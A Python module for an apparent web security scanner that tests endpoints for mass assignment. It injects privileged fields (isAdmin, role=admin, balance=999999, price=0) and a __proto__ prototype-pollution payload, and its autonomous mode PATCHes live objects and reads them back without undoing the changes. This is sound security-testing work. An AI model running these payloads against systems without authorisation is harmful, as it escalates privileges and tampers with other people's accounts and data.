import json
import urllib.parse

from webbuddy.sdk import Finding, Module, Option, http

# Privileged fields an object binder should never accept from the client.
# (name, value, severity-when-accepted). Booleans use real True so JSON emits `true`.
PRIVILEGED_FIELDS = [
    ("isAdmin", True, "high"), ("is_admin", True, "high"), ("admin", True, "high"),
    ("isAdministrator", True, "high"), ("is_administrator", True, "high"), ("administrator", True, "high"),
    ("is_superuser", True, "high"), ("superuser", True, "high"), ("is_staff", True, "high"),
    ("isStaff", True, "high"), ("is_moderator", True, "medium"), ("isModerator", True, "medium"),
    ("role", "admin", "high"), ("roles", "admin", "high"), ("user_role", "admin", "high"),
    ("userRole", "admin", "high"), ("account_type", "admin", "high"), ("accountType", "admin", "high"),
    ("group", "admin", "medium"), ("groups", "admin", "medium"), ("privilege", "admin", "high"),
    ("access_level", "admin", "high"), ("accessLevel", "admin", "high"), ("permissions", "all", "high"),
    ("tier", "premium", "medium"), ("plan", "premium", "medium"),
    ("verified", True, "medium"), ("is_verified", True, "medium"), ("emailVerified", True, "medium"),
    ("email_verified", True, "medium"), ("approved", True, "medium"), ("is_active", True, "low"),
    ("active", True, "low"), ("enabled", True, "low"), ("confirmed", True, "medium"),
    ("balance", 999999, "high"), ("credit", 999999, "high"), ("credits", 999999, "high"),
    ("discount", 100, "medium"), ("price", 0, "medium"), ("quota", 999999, "medium"),
]

# Prototype-pollution crossover: pollute the prototype with an admin flag
PROTO_FIELD = ("__proto__", {"wbIsAdmin": True})


@Module(dependencies=["http-probe"],
        description="Adds privileged fields (isAdmin, role, balance, ...) to create/update bodies and checks if they bind",
        options=[Option("target", "Test only this URL instead of the discovered host")])
def MassAssignment(target, context):
    if context.request:
        return RequestMode(context.request, context.rate)
    Url = target if target.startswith("http") else f"https://{target}"
    return UrlMode(Url, context.rate)


# Strongest mode: mutate a captured create/update request and look for the field reflected back
def RequestMode(request, rate: float):
    ContentType = request.ContentType().lower()
    if "json" in ContentType:
        Base = ParseJson(request.body)
        if not isinstance(Base, dict):
            return []
        Builder = BuildJson
    elif "x-www-form-urlencoded" in ContentType or (request.body and not ContentType):
        Base = dict(urllib.parse.parse_qsl(request.body))
        Builder = BuildForm
    else:
        return []

    Baseline = http.Request(request.method, request.url, data=request.body or None,
                            headers=request.headers, timeout=12, rate=rate, redirects=False)
    if not Baseline.status or Baseline.status >= 500:
        return []
    BaselineJson = ParseJson(Baseline.text)

    Findings = []
    for Field, Value, Severity in PRIVILEGED_FIELDS + [PROTO_FIELD + ("medium",)]:
        if isinstance(Base, dict) and Field in Base:
            continue  # already a legitimate field, reflection would prove nothing
        Body = Builder(Base, Field, Value)
        Response = http.Request(request.method, request.url, data=Body, headers=request.headers,
                                timeout=12, rate=rate, redirects=False)
        if not Response.status:
            continue
        Target = ProtoProbeKey(Field, Value)
        if Accepted(Response, BaselineJson, Target[0], Target[1]):
            Findings.append(Report(request.url, Field, Value, Severity, confirmed=False))
    return Findings


# Autonomous mode: read the object, PATCH each privileged field, then read it back to prove persistence
def UrlMode(url: str, rate: float):
    Initial = http.Request("GET", url, timeout=12, rate=rate, redirects=False)
    if not Initial.status or not isinstance(ParseJson(Initial.text), dict):
        return []

    Writable = []
    for Field, Value, Severity in PRIVILEGED_FIELDS:
        Body = json.dumps({Field: Value})
        Response = http.Request("PATCH", url, data=Body, headers={"Content-Type": "application/json"},
                                timeout=12, rate=rate, redirects=False)
        if Response.status in (401, 403, 404, 405, 501) or not Response.status:
            return []  # endpoint is not client-writable; stop to stay quiet
        if Response.status < 300:
            Writable.append((Field, Value, Severity))

    if not Writable:
        return []
    # One read-back: a privileged field still present after the write is real mass assignment, not an echo
    Persisted = ParseJson(http.Request("GET", url, timeout=12, rate=rate, redirects=False).text)
    Findings = []
    for Field, Value, Severity in Writable:
        if isinstance(Persisted, dict) and FindKeyValue(Persisted, Field, Value):
            Findings.append(Report(url, Field, Value, Severity, confirmed=True))
    return Findings


def Report(url: str, field, value, severity: str, confirmed: bool):
    How = ("persisted after a read-back" if confirmed else "was reflected in the response")
    Sev = severity if confirmed else Downgrade(severity)
    return Finding(f"Mass assignment: {field} accepted", url, severity=Sev, module="mass-assignment",
                   key=field, evidence=f"Injected {field}={value!r} and it {How}. The object binder accepts a "
                                       f"privileged field from the client -- privilege escalation / tampering."
                                       f"{'' if confirmed else ' Confirm persistence with an authenticated read.'}")


# Reflection alone (no read-back) is weaker evidence, so cap it one level down
def Downgrade(severity: str) -> str:
    return {"high": "medium", "medium": "low", "low": "low"}[severity]


def BuildJson(base: dict, field, value) -> str:
    Copy = dict(base)
    Copy[field] = value
    return json.dumps(Copy)


def BuildForm(base: dict, field, value) -> str:
    Copy = dict(base)
    Copy[field] = "true" if value is True else value
    return urllib.parse.urlencode(Copy)


# __proto__ pollution reflects under its inner key, so detection targets that instead
def ProtoProbeKey(field, value):
    if field == "__proto__" and isinstance(value, dict):
        Key = next(iter(value))
        return Key, value[Key]
    return field, value


def Accepted(response, baselineJson, field, value) -> bool:
    Parsed = ParseJson(response.text)
    if isinstance(Parsed, dict) or isinstance(Parsed, list):
        if FindKeyValue(Parsed, field, value) and not FindKeyValue(baselineJson, field, value):
            return True
    return False


def ParseJson(text):
    if not text:
        return None
    try:
        return json.loads(text)
    except (ValueError, TypeError):
        return None


# Recursively true if any object has `field` (case-insensitive) loosely equal to `value`
def FindKeyValue(node, field, value) -> bool:
    Wanted = str(value).lower()
    FieldLower = field.lower()
    if isinstance(node, dict):
        for Key, Item in node.items():
            if Key.lower() == FieldLower and str(Item).lower() == Wanted:
                return True
            if FindKeyValue(Item, field, value):
                return True
    elif isinstance(node, list):
        for Item in node:
            if FindKeyValue(Item, field, value):
                return True
    return False
